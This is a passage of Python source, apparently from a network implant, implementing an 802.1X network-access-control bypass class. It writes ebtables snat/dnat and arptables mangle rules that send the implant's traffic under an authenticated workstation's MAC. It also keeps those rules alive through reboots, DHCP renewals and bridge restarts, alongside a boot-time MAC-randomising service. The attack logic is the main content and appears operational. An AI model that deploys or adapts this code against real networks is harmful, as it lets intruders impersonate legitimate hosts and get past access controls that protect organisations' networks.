        That ruling stands. What changed is how a rule of this rung's
        is recognised: by its own shape in the chain rather than by a
        spec rebuilt from this object's fields. A rebuilt spec has to
        know what the last process knew, and twice it did not --

          * the inbound pairs were never in it at all, because a later
            process does not know which addresses the bridge held when
            they went in;
          * and these two name the bridge's own MAC, which **this
            repository re-randomises at every boot**:
            `raccoon-macspoof.service`, installed and `systemctl
            enable`d by both setup scripts, runs `macchanger -m
            <OUI>:$(openssl rand -hex 3)` on both member ports before
            `network-pre.target`. Measured over two boots: boot 1's
            four `dnat` rules and two `snat` rules all survived boot
            2's delete-before-add, stood **first** in their chains and
            won -- the implant's own lease and the operator's
            management address both at 100% packet loss while `status`
            said `active`, and 0% again with just boot 1's four `dnat`
            rules deleted.

        So `_rule_sweeps` keys on the **host's** MAC, which every one of
        the six rules names and which no boot of this device changes.
        """
        if not self._rewrite_from or not self.victim_mac:
            return []
        # The switch-facing port is the one that carries them --
        # measured, `pcnt = 5` there and `pcnt = 0` on the bridge in
        # every run, because a locally-originated frame is `-o` the
        # bridge only when something is bound to the bridge itself as a
        # non-forwarding path. The second rule stays as a cheap
        # backstop and is named here so nobody reads its zero counter
        # as a defect.
        return [("ebtables -t nat",
                 "POSTROUTING -s %s -o %s -j snat --to-source %s"
                 % (self._rewrite_from, device, self.victim_mac))
                for device in (self.upstream, self.bridge)]

    def _bridge_addresses(self):
        """Every IPv4 address the bridge holds, or None if unreadable.

        **None and not `[]`, which is the ruling every other reader in
        this file follows.** `ip -4 -o addr show dev br0` exits non-zero
        for a device that is not there, and the empty list it used to
        answer is also the answer for a bridge that holds nothing -- so
        `reconcile` read "the bridge exists and has no address" from a
        kernel that had no bridge, and *deleted the inbound rules on
        that reading*, with a sentence saying the address had gone.
        `watchdog.restart_bridge` produces exactly that state between
        its `ip link del` and `ip link add`.
        """
        try:
            r = _run("ip -4 -o addr show dev %s" % self.bridge, check=False)
        except (OSError, subprocess.SubprocessError) as exc:   # pragma: no cover
            logger.debug("the bridge's addresses could not be read: %s", exc)
            return None
        if r is None or r.returncode != 0:
            logger.debug("%s could not be read for its addresses: %s",
                         self.bridge,
                         (r.stderr or "").strip() if r is not None else "-")
            return None
        found = []
        # `\binet ` is the whole anchor: `ip -o addr show` prints the
        # broadcast address as `brd <addr>`, which this cannot reach, so
        # a second guard on the prefix separator would be a branch no
        # input can take the other way.
        for match in re.findall(r"\binet (\d{1,3}(?:\.\d{1,3}){3})",
                               r.stdout or ""):
            if match not in found:
                found.append(match)
        return found

    def _inbound_rules(self, addresses=None):
        """One `PREROUTING dnat` pair per address the bridge holds.

        **Per address, and two earlier shapes were not.** The rules
        hand back what the router sends to the host's MAC for an
        address *this* device holds -- which the four rules above make
        it do for every one of them, by rewriting the source MAC and
        the ARP sender alike.

          * `-s <gateway_mac> -d <victim_mac>` took **every** frame the
            router sent the host, which is how the host lost its
            network.
          * `--ip-dst <own lease>` took exactly one address: measured,
            the operator's documented management address on `br0` went
            from 0% packet loss to **100%** the moment this rung fired,
            and the operator's packets for it were delivered to the
            authenticated workstation's NIC.
          * `! --ip-dst <victim_ip>` -- everything for that MAC except
            the host's own address -- covered every address this device
            holds, and then broke the **host** instead: measured, a
            host that took a second address of its own lost it in both
            directions, 100% each way.

        So the question is asked of the kernel: `ip -4 addr show dev
        <bridge>`, one pair per answer. A host's addresses are never
        the bridge's, so nothing of the host's is ever matched.

        Every rule names `victim_mac`, which is the one marker
        `_identity_rules_left` reads in all three chains, and
        `--to-destination <bridge MAC>`, which is what
        `_sweep_inherited_inbound` recognises as this device's own.
        """
        if not self.victim_mac or not self._rewrite_from:
            return []
        if addresses is None:
            # A bridge whose addresses cannot be read gets no pair:
            # see `_bridge_addresses`, which answers None for that and
            # `[]` for a bridge that genuinely holds nothing.
            addresses = self._bridge_addresses() or []
        rules = []
        for address in addresses:
            for match in ("-p IPv4 --ip-dst %s" % address,
                          "-p ARP --arp-ip-dst %s" % address):
                rules.append(
                    ("ebtables -t nat",
                     "PREROUTING -i %s -d %s %s -j dnat "
                     "--to-destination %s"
                     % (self.upstream, self.victim_mac, match,
                        self._rewrite_from)))
        return rules

    # The wildcard `_identity_candidates` puts where a MAC goes, so that
    # one shape description serves both readers. Two existed, and they
    # differed: the identity reader accepted a `POSTROUTING snat` with
    # no `-s` match where the sweep required one, which made a rule
    # acceptable as *the identity* and then not sweepable.
    _ANY_MAC = "<any-mac>"

    # Per chain, where a rule of this rung's shape names the identity.
    _MAC = r"([0-9a-f]{2}(?::[0-9a-f]{2}){5})"
    _IDENTITY_IN_CHAIN = {
        "ebtables nat POSTROUTING": r"--to-src(?:ource)? " + _MAC,
        "ebtables nat PREROUTING": r" -d " + _MAC,
        "arptables OUTPUT": r"--mangle-mac-s " + _MAC,
    }

    def _identity_candidates(self):
        """Every MAC a rule of this rung's *shape* rewrites to, by chain.

        `{mac: {chain name: how many}}`, read from all three chains with
        the same shape test the sweep uses, with the MAC itself as the
        wildcard. A MAC that appears here is one **something** on this
        device is borrowing; whose it is, is a separate question, and
        the two have separate answers:

          * `_identity_rules_left` **reports** every one of them, because
            reporting what is on the device is always safe and because
            deriving from `POSTROUTING` alone was blind in exactly the
            state this rung produces when its outbound half is flushed
            -- measured, four live rules under the host's MAC and a
            teardown that answered `torn-down` over them;
          * `_rewritten_identity` **deletes** only on the full
            fingerprint below, because deleting what this rung did not
            install is the harm its whole delete path exists to avoid.
        """
        seen = {}
        for read, _delete, name, needs_all, needs_any in self._rule_sweeps(
                mac=self._ANY_MAC):
            try:
                r = _run(read, check=False)
            except (OSError, subprocess.SubprocessError) as exc:
                logger.debug("%s could not be run: %s", read, exc)
                continue
            if r is None or r.returncode != 0:
                continue
            for line in (r.stdout or "").splitlines():
                low = line.strip().lower()
                if not low.startswith("-"):
                    continue
                if not all(token in low for token in needs_all
                           if self._ANY_MAC not in token):
                    continue
                if needs_any and not any(token in low for token in needs_any):
                    continue
                # **Where the identity is written differs by chain**,
                # which is why this is a map and not one pattern: the
                # two source rewrites rewrite *to* it, the two ARP
                # manglings mangle *to* it, and the inbound rules match
                # `-d` on it -- their `--to-dst` is the *bridge's* MAC.
                # One pattern over all three read the bridge's address
                # as a candidate identity and the host's not at all.
                found = re.search(self._IDENTITY_IN_CHAIN[name], low)
                if found:
                    seen.setdefault(found.group(1), {})
                    seen[found.group(1)][name] = (
                        seen[found.group(1)].get(name, 0) + 1)
        return seen

    def _identity_marks(self):
        """Which candidate MACs a teardown of *this* rung may report.

        **Between the sweep's question and none at all.** Reporting
        every candidate was the first form, and a real lab run found
        what it costs: an operator with a source rewrite and two ARP
        manglings of their own on this bridge made a teardown that had
        installed **nothing** answer with two residue sentences, which
        `main.py` turns into `"failed"` -- an operator sent to recover a
        device that was never touched.

        So a candidate is reported when either

          * its whole fingerprint is in the chains, which is what the
            sweep deletes on; or
          * it appears in a `PREROUTING dnat` of this rung's shape,
            which is the one rule nobody writes by accident: it names
            the switch-facing port, a MAC to match on, *and* an address
            this bridge holds, together.

        The second arm is what keeps the case the fingerprint cannot
        see -- this rung's outbound half flushed, four rules left under
        the host's MAC, and a fresh object's teardown answering
        `torn-down` over them. Measured.
        """
        marks = []
        for mac, chains in sorted(self._identity_candidates().items()):
            whole = (chains.get("ebtables nat POSTROUTING", 0) >= 2
                     and chains.get("arptables OUTPUT", 0) >= 2)
            if whole or chains.get("ebtables nat PREROUTING", 0):
                marks.append(mac)
        return marks

    def _rewritten_identity(self):
        """The MAC *this rung's own* rules rewrite to, or None.

        **So that a process which never climbed can still delete them.**
        `main.py` holds a fresh `NACBypass` on every shutdown of an
        enabled build, and the rung-4 restore builds one at every boot:
        measured, such an object could neither sweep nor report, because
        both are keyed on `victim_mac` and only `discover_hosts` sets
        it. Two `dnat` rules under an authenticated workstation's MAC
        stayed live in the kernel while `_stop_the_sequence` answered
        `torn-down`.

        **And it answers only on the whole fingerprint, which is the
        correction.** The first form took the first `POSTROUTING snat`
        on this bridge and called its `--to-src` "the MAC this device's
        rules rewrite to". Measured on a shutdown of a sequence that
        installed **nothing** -- `nac_bypass`'s own documented common
        case, reached through `main.py`'s `_stop_each` regardless of
        what the sequence did: it derived an **operator's** MAC from an
        operator's own rule and deleted all three of their rules, with
        `_teardown_left` empty and the journal asserting the MAC was
        this device's. That is the harm `_sweep_own_rules` exists to
        avoid, under a narrower name.

        The fingerprint is what one MAC cannot be borrowed by accident:
        **both** source rewrites, on the switch-facing port *and* on the
        bridge, **and** both ARP manglings, request and reply. This rung
        installs all four in one call and the sweep removes all four in
        one call, so any proper subset is somebody else's rule or a
        state this object may not attribute to itself. `software/setup/
        nac_bypass.sh` -- the same rung done by hand, and a co-resident
        writer of these chains -- writes the two source rewrites and no
        ARP mangling, so it does not match, and its rules are left for
        whoever ran it.

        Read only when `victim_mac` is unknown, so the ordinary path
        keeps the narrower key.
        """
        for mac, chains in sorted(self._identity_candidates().items()):
            if (chains.get("ebtables nat POSTROUTING", 0) >= 2
                    and chains.get("arptables OUTPUT", 0) >= 2):
                logger.info(
                    "nac_bypass: this object never took an identity, and "
                    "every one of this rung's four rewrite rules is in the "
                    "chains under %s -- that is the identity this device "
                    "borrowed, and what the sweep is keyed on", mac)
                return mac
        return None

    def _rule_sweeps(self, mac=None):
        """How to find this rung's own rules in each of the three chains.

        `(read command, delete command, chain, every token such a rule
        has, any one of these)`.

        **Keyed on the host's MAC and the rule's shape, never on the
        bridge's MAC and never on an address this process learned.**
        Both of those have been tried and both are wrong across a
        reboot:

          * an address this process leased is unknown to the next one,
            so the inbound pairs could not be named at all and two
            rules outlived every record of them;
          * the bridge's own MAC changes at every boot, because
            `raccoon-macspoof.service` -- which this repository
            installs *and* enables -- re-randomises both member ports.
            Measured: one `dnat` pair per address plus one `snat` pair
            per boot, accumulating for ever, with the stale pair first
            in the chain and therefore the one that wins.

        The host's MAC is in every one of the six rules -- the two
        `snat` rewrite *to* it, the two `dnat` match `-d` on it, and the
        two `arptables` mangle *to* it -- it is the identity this rung
        exists to borrow, and nothing this device does changes it. The
        shape is what keeps it from being a blanket: an operator's own
        `dnat` to this bridge for a listener was deleted by the previous
        key, and measured against the shape it stays
        (`--ip-dport 8443`, no `-d <host MAC>`, so no match).

        Each device is matched with a trailing space, so `-o br0 ` is
        not found in `-o br01` -- the same "a device is a device and not
        text" ruling `_route_through` makes.
        """
        if mac is None:
            mac = (self.victim_mac or "").lower()
            if not mac:
                # **Asked of the rules themselves**, which is what lets
                # a process that never climbed delete a previous one's:
                # see `_rewritten_identity`. A sweep for the string
                # "None" would delete by accident what it cannot name,
                # so an unanswerable chain still yields nothing.
                mac = (self._rewritten_identity() or "").lower()
        if not mac:
            return []
        return [
            ("ebtables -t nat -L POSTROUTING",
             "ebtables -t nat -D POSTROUTING", "ebtables nat POSTROUTING",
             ("-j snat", "--to-src %s" % mac, "-s "),
             ("-o %s " % self.upstream, "-o %s " % self.bridge)),
            ("ebtables -t nat -L PREROUTING",
             "ebtables -t nat -D PREROUTING", "ebtables nat PREROUTING",
             ("-j dnat", "-d %s" % mac, "-i %s " % self.upstream),
             ("--ip-dst ", "--arp-ip-dst ")),
            ("arptables -S OUTPUT",
             "arptables -D OUTPUT", "arptables OUTPUT",
             ("-j mangle", "--mangle-mac-s %s" % mac,
              "-o %s " % self.bridge, "--opcode "),
             ()),
        ]

    @staticmethod
    def _delete_spec(line: str) -> str:
        """One printed rule as a spec its own tool will take back.

        Measured on `ebtables 1.8.9 (nf_tables)` and `arptables
        v1.8.9`: `ebtables -L` prints `--to-dst`/`--to-src` and appends
        `--dnat-target ACCEPT`/`--snat-target ACCEPT`, and `arptables
        -S` prints a whole `-A OUTPUT ...` command with the opcode as a
        number. All three chains round-trip after these substitutions;
        the `--opcode 1` form is what `-D` takes back, and a `!`
        negation survives verbatim.
        """
        spec = line.split(", pcnt")[0].strip()
        if spec.startswith("-A "):
            spec = spec.split(None, 2)[2] if len(spec.split()) > 2 else ""
        return (spec.replace(" --dnat-target ACCEPT", "")
                    .replace(" --snat-target ACCEPT", "")
                    .replace("--to-dst", "--to-destination")
                    .replace("--to-src", "--to-source"))

    def _own_rules_in_chains(self):
        """`(found, blind)`: this rung's rules as the kernel prints them.

        `found` is `(delete command, printed line, chain name)` per
        rule; `blind` names each chain that could not be read.

        **One read, two readers**: the sweep deletes what this finds and
        `reconcile` counts it. A second implementation of the same shape
        test would drift from the first, which is the defect that put
        the rule text in two places to begin with.
        """
        found = []
        blind = []
        for read, delete, name, needs_all, needs_any in self._rule_sweeps():
            try:
                r = _run(read, check=False)
            except (OSError, subprocess.SubprocessError) as exc:
                # The tool is not here, so neither are its rules:
                # `apply_rewrite_rules` runs the same binary, so a rule
                # it could not add is not residue either.
                logger.debug("%s could not be run: %s", read, exc)
                continue
            if r is None or r.returncode != 0:
                # **Unknown is not absent**, which is the ruling
                # `_routes_a_default_through` already follows about the
                # main table. An `xtables`/`nft` lock held by this
                # device's own sniffer answered "no rules of mine here",
                # silently, into an accumulation nothing could find.
                logger.warning(
                    "nac_bypass: %s could not be read (%s), so nothing "
                    "here can say whether this rung's rules are in it",
                    name, (r.stderr or "").strip() if r is not None
                    else "no answer")
                blind.append(name)
                continue
            for line in (r.stdout or "").splitlines():
                low = line.strip().lower()
                if not low.startswith("-"):
                    continue          # chain headers and blank lines
                if not all(token in low for token in needs_all):
                    continue
                if needs_any and not any(token in low for token in needs_any):
                    continue
                found.append((delete, line.strip(), name))
        return found, blind

    @staticmethod
    def _addresses_covered(found):
        """`{address: [(delete, line, chain)]}` from a chain reading.

        One reader, because the expression existed twice -- in
        `reconcile`'s fourth step and in the pair installer -- and two
        copies of a regular expression over kernel output is the
        drift `_own_rules_in_chains` was written against.
        """
        covered = {}
        for delete, line, name in found:
            for match in re.findall(
                    r"--(?:arp-)?ip-dst (\d{1,3}(?:\.\d{1,3}){3})",
                    line.lower()):
                covered.setdefault(match, []).append((delete, line, name))
        return covered

    def _install_missing_pairs(self, addresses, found=None):
        """Add the inbound pair for each address that has none yet.

        The one writer of those rules, read by `configure_network` and
        by `reconcile`'s fourth step: two call sites added them without
        asking, and an address the bridge already held got two
        identical pairs. Answers `(added, refused)`.

        `found` is a chain reading the caller already has; without one
        this reads the chains itself.
        """
        if found is None:
            found, _blind = self._own_rules_in_chains()
        have = self._addresses_covered(found)
        added, refused = [], []
        for address in addresses:
            if address in have:
                continue
            pair = self._inbound_rules([address])
            # **And the adds' answer is read**, which is available here
            # where a `-D`'s is not: `ebtables -A` fails only when it
            # really failed. An address reported as covered when its
            # rule was refused is the silence the reconciler exists to
            # end.
            if pair and all(_run_quiet("%s -A %s" % rule) for rule in pair):
                added.append(address)
            else:
                refused.append(address)
        return added, refused

    def _sweep_own_rules(self):
        """Delete this rung's rules from all three chains. Never raises.

        Reads each chain, keeps the lines that are this rung's by
        `_rule_sweeps`' key, and feeds each one back to its own tool as
        a `-D`. That is the delete the install makes before it adds --
        "a repeat must not leave two copies", and `ebtables`/`arptables`
        have no `replace` keyed on a rule's own words -- and the one the
        teardown makes, and the one a *later boot* can make at all.

        **A chain that cannot be read is said out loud**, which is the
        ruling `_routes_a_default_through` already follows about the
        main table: *"a reading that failed must not be reported as 'the
        route is gone'"*. An `xtables`/`nft` lock held by this device's
        own sniffer, or a chain this kernel will not show, answered
        "no rules of mine here" -- silently, into an accumulation
        nothing could then find. A tool that is **not installed** is a
        different answer and claims nothing: `apply_rewrite_rules` runs
        the same binary, so a rule it could not add is not residue.
        """
        found, self._sweep_blind = self._own_rules_in_chains()
        removed = []
        for delete, line, name in found:
            spec = self._delete_spec(line)
            if not spec:
                continue
            _run_quiet("%s %s" % (delete, spec))
            removed.append("%s %s" % (name, spec))
        return removed

    def _arp_mangle_rules(self):
        """The two `arptables` rules, as `(command, spec)`.

        The same rewrite as the two `snat` rules, so the router learns
        this implant's address at the host's MAC and the port sees one
        MAC. Measured: this implant's lease and the host's own address
        both at the host's MAC in the router's neighbour table.

        **Swept like the other four, which they once were not.** They
        were absent from the delete-before-add -- whose own docstring
        says "a repeat must not leave two copies" -- and `arptables -D`
        removes the *first* match. Measured over two climbs: four rules
        in the chain and the teardown's two deletes leaving two, one
        pair per boot for ever, which is exactly the footprint
        `enable_eapol_forwarding` records for the ACCEPT it fixed.
        `_rule_sweeps` covers this chain now.
        """
        if not self.victim_mac:
            return []
        return [("arptables",
                 "OUTPUT -o %s --opcode %s -j mangle --mangle-mac-s %s"
                 % (self.bridge, opcode, self.victim_mac))
                for opcode in ("request", "reply")]

    def _drop_own_nat_rules(self):
        """Delete this rung's rules in all three chains, and nothing else.

        One call, because there is one delete path: see
        `_sweep_own_rules`. Two stood here -- a spec rebuilt from this
        object's fields, which a later boot cannot rebuild, and a sweep
        keyed on the bridge's MAC, which this device re-randomises at
        every boot.
        """
        return self._sweep_own_rules()

    def reconcile(self):
        """Make the kernel match what this rung needs, and say what moved.

        **The component this rung did not have, and the reason four
        separate Criticals were one defect.** Everything rung 4 buys
        lives in kernel state that other things change, and nothing
        looked again:

          * this device's own boot re-randomises the bridge's MAC
            (`raccoon-macspoof.service`), which the rules were keyed on;
          * `dhclient`'s daemon renews, and a renewal onto another
            address leaves this implant squatting one the server has
            freed -- measured, and when the segment then hands that
            address to the authenticated host, the host cannot use it
            and *this* implant answers its ICMP and ARP;
          * an address the bridge takes **after** the install has no
            inbound pair, so it reads 100% packet loss and its frames
            are delivered to the authenticated host's NIC -- and at a
            cold boot the bridge has no address at all when the pairs
            go in, with `management_ip: "dhcp"` racing them;
          * `watchdog.restart_bridge` deletes and re-adds the bridge,
            which takes the lease, the address and the default route
            with it, while `_phase` stayed `"active"` and `status` kept
            reporting the rung as working.

        Each of those is "the world moved and the rules did not". So
        this is called on a timer for as long as the rung is up, and
        every answer comes **from the kernel** rather than from this
        object's bookkeeping: which MAC the bridge wears, which
        addresses it holds, which of this rung's rules are in the
        chains, whether the default route is there. A reconciler that
        trusted its own memory would be the same defect one level up --
        and it also makes this idempotent, so a process that restarts
        into a half-configured device converges instead of accumulating.

        **No `dhclient` here.** The client's daemon survives the bridge
        bounce and keeps the lease (measured: `pid` alive, lease file
        renewed), so the address can be put back from the lease file in
        one `ip addr replace` -- no second DHCP transaction, nothing new
        on the wire, and nothing that could block this timer for the
        90 s a `dhclient` run may take. A lease this rung never got is
        not acquired here either: that is `configure_network`'s one
        attempt, and the ladder's arithmetic priced one.

        Returns the sentences for what it changed, empty when the device
        already agreed.
        """
        if not self._rules_applied:
            # Nothing to hold true yet: before the rules are in there is
            # no state of this rung's to reconcile, and a reconciler that
            # ran during the sequence would race it.
            return []
        # **Under the teardown lock**, because the two are exact
        # opposites: a tick that re-added the six rules while `stop()`
        # was deleting them would leave the device rewriting under the
        # host's identity with every record saying it had been torn
        # down. `stop()` lowers `_running` *before* it takes the lock,
        # so a tick that gets the lock second finds the flag down.
        with self._teardown_lock:
            if not self._running:
                return []
            return self._reconcile_once()

    def _reconcile_once(self):
        """One reconcile pass, holding `_teardown_lock`. See `reconcile`."""
        did = []
        found, self._sweep_blind = self._own_rules_in_chains()

        # ── 1. The key: does the bridge still wear the MAC the rules
        #       rewrite from? ──
        mac = self._bridge_mac()
        if mac is None:
            # **Unknown is not absent**, and this is the one state the
            # fault this method was written for passes through:
            # `watchdog.restart_bridge` deletes the bridge and re-adds
            # it, so between those two commands there is no device to
            # read. Nothing below can be decided from a kernel that has
            # no bridge -- an address is not "gone from the bridge",
            # the bridge is gone -- so this pass says so and waits.
            self._drift = did = [
                "%s does not exist, so nothing about this rung can be "
                "read or repaired this pass" % self.bridge]
            self._incomplete(found)
            logger.warning("nac_bypass: %s does not exist, so this pass "
                           "repaired nothing", self.bridge)
            return did
        if mac == self.victim_mac:
            # Something outside this rung put the host's MAC on the
            # bridge -- the state `apply_rewrite_rules` refuses, because
            # the kernel then delivers every frame for the host locally
            # and takes the host off the network. Re-keying to it would
            # install `-s <host> --to-source <host>`, so this is named
            # and not touched.
            did.append(
                "the bridge wears the host's own MAC (%s), which is not "
                "something this rung can rewrite from: its rules are "
                "left as they are" % mac)
        elif mac != self._rewrite_from:
            # The sweep finds the old rules by the host's MAC and their
            # shape, which is exactly why it is not keyed on the
            # bridge's: this is the boot-to-boot case happening live.
            swept = self._sweep_own_rules()
            was, self._rewrite_from = self._rewrite_from, mac
            for rule in self._outbound_rules() + self._arp_mangle_rules():
                _run_quiet("%s -A %s" % rule)
            found, self._sweep_blind = self._own_rules_in_chains()
            self._rekeyed += 1
            did.append(
                "the bridge's MAC is %s where this rung's rules rewrote "
                "from %s, so %d rule(s) were swept and the six re-keyed"
                % (mac, was, len(swept)))
            logger.warning(
                "nac_bypass: the bridge's MAC changed from %s to %s under "
                "this rung's rules -- %d stale rule(s) removed and the "
                "rewrite re-keyed. Nothing could leave under the host's "
                "identity in between", was, mac, len(swept))
        else:
            # ── 1b. Are the four rewrite rules still there at all? ──
            #
            # **The half this method did not repair, and it is the
            # irreversible one.** Only the re-key above re-installed
            # them, and only when the bridge's MAC had changed -- so
            # anything that flushed `POSTROUTING` or `arptables OUTPUT`
            # left this implant originating under the *bridge's* own
            # MAC: a second source address on an 802.1X port, which is
            # what a port-security violation is, and it takes the
            # authenticated host down with this implant. Measured:
            # `POSTROUTING` flushed, `drift: []`, nothing put back for
            # the life of the device, and the frames leaving under the
            # bridge's MAC in a capture at the router.
            # `software/setup/nac_bypass.sh` flushes that table in both
            # of its own paths, and it ships on the same image.
            want = {"ebtables nat POSTROUTING": 2, "arptables OUTPUT": 2}
            short = {name: count for name, count in want.items()
                     if sum(1 for _d, _l, n in found if n == name) != count
                     and name not in self._sweep_blind}
            if short:
                # Delete what is there of those two groups by its own
                # printed form and add all four, so a chain holding one
                # of a pair does not end up holding three.
                for delete, line, name in found:
                    if name in short:
                        spec = self._delete_spec(line)
                        if spec:
                            _run_quiet("%s %s" % (delete, spec))
                for rule in self._outbound_rules() + self._arp_mangle_rules():
                    _run_quiet("%s -A %s" % rule)
                found, self._sweep_blind = self._own_rules_in_chains()
                did.append(
                    "this rung's four rewrite rules were not all in the "
                    "chains (%s), so they were put back: without them "
                    "this implant originates under the bridge's own MAC, "
                    "a second address on the port"
                    % ", ".join(sorted(short)))
                logger.warning(
                    "nac_bypass: %s did not hold this rung's rewrite "
                    "rules; all four have been put back. Until this pass "
                    "this implant's frames left under %s instead of %s",
                    ", ".join(sorted(short)), self._rewrite_from,
                    self.victim_mac)

        # ── 2. The lease: has the client renewed onto another address? ──
        if self._lease_taken:
            leased, prefix, router = _lease_fields(_NAC_DHCP_LEASE)
            held = (self._address_taken or "").split("/")[0]
            if leased and leased == self.victim_ip:
                # The same refusal `configure_network` makes: a relay
                # that read the Ethernet source offered the host's own
                # address, and taking it makes the two a duplicate pair.
                did.append(
                    "the DHCP client renewed onto %s, which is the "
                    "address the host holds, so it was not taken"
                    % leased)
            elif leased and held and leased != held:
                _run_quiet("ip addr del %s dev %s"
                           % (self._address_taken, self.bridge))
                moved = "%s/%d" % (leased, prefix)
                if _run_quiet("ip addr replace %s dev %s"
                              % (moved, self.bridge)):
                    self._address_taken = moved
                    did.append(
                        "the DHCP client renewed from %s onto %s, so the "
                        "bridge holds the new address and the old one is "
                        "no longer squatted" % (held, moved))
                    logger.warning(
                        "nac_bypass: the DHCP lease moved from %s to %s. "
                        "The old address is off this bridge -- squatting "
                        "one the server has freed is how the "
                        "authenticated host loses it when the segment "
                        "hands it over", held, moved)
                else:
                    did.append(
                        "the DHCP client renewed onto %s and this bridge "
                        "would not take it, so %s is still the address "
                        "this rung uses" % (leased, held))
                if router and router != self._route_taken:
                    self._adopt_displaced("reconcile")
                    if _run_quiet("ip route replace default via %s dev %s"
                                  % (router, self.bridge)):
                        self._route_taken = router
                        if router not in self._routes_taken:
                            self._routes_taken.append(router)
                        did.append(
                            "and the renewed lease names %s as the router"
                            % router)

        # ── 3. The address and the route, which a bridge bounce takes ──
        addresses = self._bridge_addresses()
        if addresses is None:
            # The device is there and its addresses could not be read.
            # Same ruling as above: nothing below is decidable.
            did.append(
                "%s's addresses could not be read, so no inbound rule "
                "was added or removed this pass" % self.bridge)
            self._drift = did
            self._incomplete(found)
            return did
        held = (self._address_taken or "").split("/")[0]
        if held and held not in addresses:
            if _run_quiet("ip addr replace %s dev %s"
                          % (self._address_taken, self.bridge)):
                reread = self._bridge_addresses()
                # **Re-read**, because step 4 deletes the pair of every
                # address the bridge does not hold: on a stale reading
                # it would delete the pair for the address this step
                # just put back.
                addresses = addresses if reread is None else reread
                did.append(
                    "%s -- this rung's own lease -- was not on %s any "
                    "more and has been put back"
                    % (self._address_taken, self.bridge))
                logger.warning(
                    "nac_bypass: %s was gone from %s and has been put "
                    "back. A bridge that is deleted and re-added takes "
                    "every address with it, and the lease this rung "
                    "holds is still valid", self._address_taken,
                    self.bridge)
            else:
                did.append(
                    "%s is not on %s and this bridge would not take it "
                    "back, so nothing can leave under this rung"
                    % (self._address_taken, self.bridge))
        # **Adopted before it is replaced**, which is the ruling the
        # three other `ip route replace default` sites in this file
        # already follow: `replace` deletes whatever default the main
        # table holds -- which can be an operator's own -- silently, and
        # a teardown that put back only the route it recorded left the
        # device with none. This is a timer, so it would have destroyed
        # one route every ten seconds with no record of any of them;
        # `replace` is idempotent, so after one pass the test below is
        # satisfied and it stops.
        self._route_present = (
            bool(self._route_taken)
            and self._routes_a_default_through(self._route_taken))
        if self._route_taken and not self._route_present:
            self._adopt_displaced("reconcile")
            if _run_quiet("ip route replace default via %s dev %s"
                          % (self._route_taken, self.bridge)):
                self._route_present = True
                did.append("the default route via %s was gone and has "
                           "been put back" % self._route_taken)
            else:
                did.append("the default route via %s is gone and was "
                           "refused, so this rung has no way out"
                           % self._route_taken)

        # ── 4. One inbound pair per address the bridge holds, asked of
        #       the chain rather than remembered ──
        covered = self._addresses_covered(found)
        added, refused = self._install_missing_pairs(addresses, found)
        for address in added:
            covered[address] = []
            did.append(
                "%s is on %s with no inbound rule, so a pair was added: "
                "without it everything the router sends to that address "
                "goes to the authenticated host's NIC"
                % (address, self.bridge))
        for address in refused:
            did.append(
                "%s is on %s and its inbound pair could not be added, "
                "so traffic for it goes to the authenticated host's NIC"
                % (address, self.bridge))
        for address, lines in sorted(covered.items()):
            if address in addresses:
                continue
            for delete, line, name in lines:
                spec = self._delete_spec(line)
                if spec:
                    _run_quiet("%s %s" % (delete, spec))
            did.append(
                "%s has an inbound rule and is not on %s any more, so "
                "the rule was removed" % (address, self.bridge))

        # ── What the next `status` reports ──
        self._covered = sorted(a for a in addresses if a in covered)
        self._uncovered = [a for a in addresses if a not in self._covered]
        self._rules_seen = len(found)
        self._chains_seen = {
            name: sum(1 for _d, _l, n in found if n == name)
            for _r, _d, name, _na, _ny in self._rule_sweeps()}
        self._reconciled_at = time.time()
        self._drift = did
        if did:
            logger.info("nac_bypass: the reconciler changed %d thing(s) "
                        "this tick", len(did))
        return did

    # `(command, which marker to look for, how to name it in a log)`.
    # **No `iptables` chain any more**: the three `-t nat SNAT` rules
    # that rewrote this implant's source address to the host's are
    # gone, because the implant has its own lease and shares nothing at
    # L3. The `PREROUTING` chain is read for the inbound address rather
    # than for the MAC, because the two rules there name this implant's
    # own IPv4 address and not the host's MAC.
    # **One marker for all three chains**, because every one of the
    # six rules names the host's MAC: the two `snat` rewrite *to* it,
    # the two `dnat` match `-d` on it, and the two `arptables` mangle
    # *to* it. The `PREROUTING` chain used to be read for this
    # implant's own lease instead, which a later process does not know
    # -- so the chain was never read at all and two rules outlived
    # every record of them.
    _RULE_CHAINS = (
        ("ebtables -t nat -L POSTROUTING", "mac", "ebtables nat POSTROUTING"),
        ("ebtables -t nat -L PREROUTING", "mac", "ebtables nat PREROUTING"),
        ("arptables -S OUTPUT", "mac", "arptables OUTPUT"),
    )

    def _identity_rules_left(self):
        """Chains that still name the host's MAC or IP, as sentences.

        **The answer to the rule deletes, which cannot come from their
        exit status.** Every other teardown step reads `_run_quiet`'s
        bool; these eight cannot, because measured on a real kernel a
        `-D` answers exit 1 with the *same* sentence -- "Bad rule (does
        a matching rule exist in that chain?)" -- for a rule that is
        absent, for an unknown chain, and under `xtables` lock
        contention. An absent rule is the **normal** case here (a second
        `stop()`, or a sequence that refused before the rules went in),
        so turning a refusal into a residue claim would report `failed`
        for every ordinary repeat teardown. That is worse than saying
        nothing.

        So the question is asked of the tables instead, once per chain
        rather than once per rule: is the *host's* identity still being
        written by anything in them? `ebtables -C` is not a check at all
        -- it is `--change-counters`, measured: "The command -C needs at
        least 2 arguments" -- and a text match against each rule's own
        words is not available either, because the tools reprint them:
        `arptables` turns `--opcode request` into `--opcode 1`, and
        `ebtables` turns `--to-source` into `--to-src ... --snat-target
        ACCEPT`. The host's MAC and IPv4 address survive that reprinting
        verbatim, which is why they are the marker.

        This is deliberately a question about the *host's identity* and
        not about this object's bookkeeping: it catches a delete the
        kernel refused, and equally a rule this object installed and
        `_own_nat_rules` does not know about -- the drift that left three
        `iptables` SNATs behind with an empty ledger. A rule an operator
        wrote that happens to name the same address is reported too, and
        that is the right way round: the sentence says what is still on
        the device, not whose it is.

        A tool that is not installed answers nothing, and nothing is
        claimed: `apply_rewrite_rules` runs the same binary, so a rule
        it could not add is not residue either.
        """
        # **Lower-cased on this side only.** `ebtables` and `arptables`
        # normalise a MAC to lower case on output even when it was
        # entered upper case -- measured -- so the listing never needs
        # folding; `victim_mac` does, because `_discover_downstream_mac`
        # lower-cases what it returns but a MAC from configuration or
        # read back from `ip link` need not be.
        # **And asked of the rules when this object has no identity of
        # its own**, which is what a fresh object built by `main.py`'s
        # shutdown or by the rung-4 restore always is: see
        # `_rewritten_identity`. Measured before that: two `dnat` rules
        # under an authenticated workstation's MAC live in the kernel
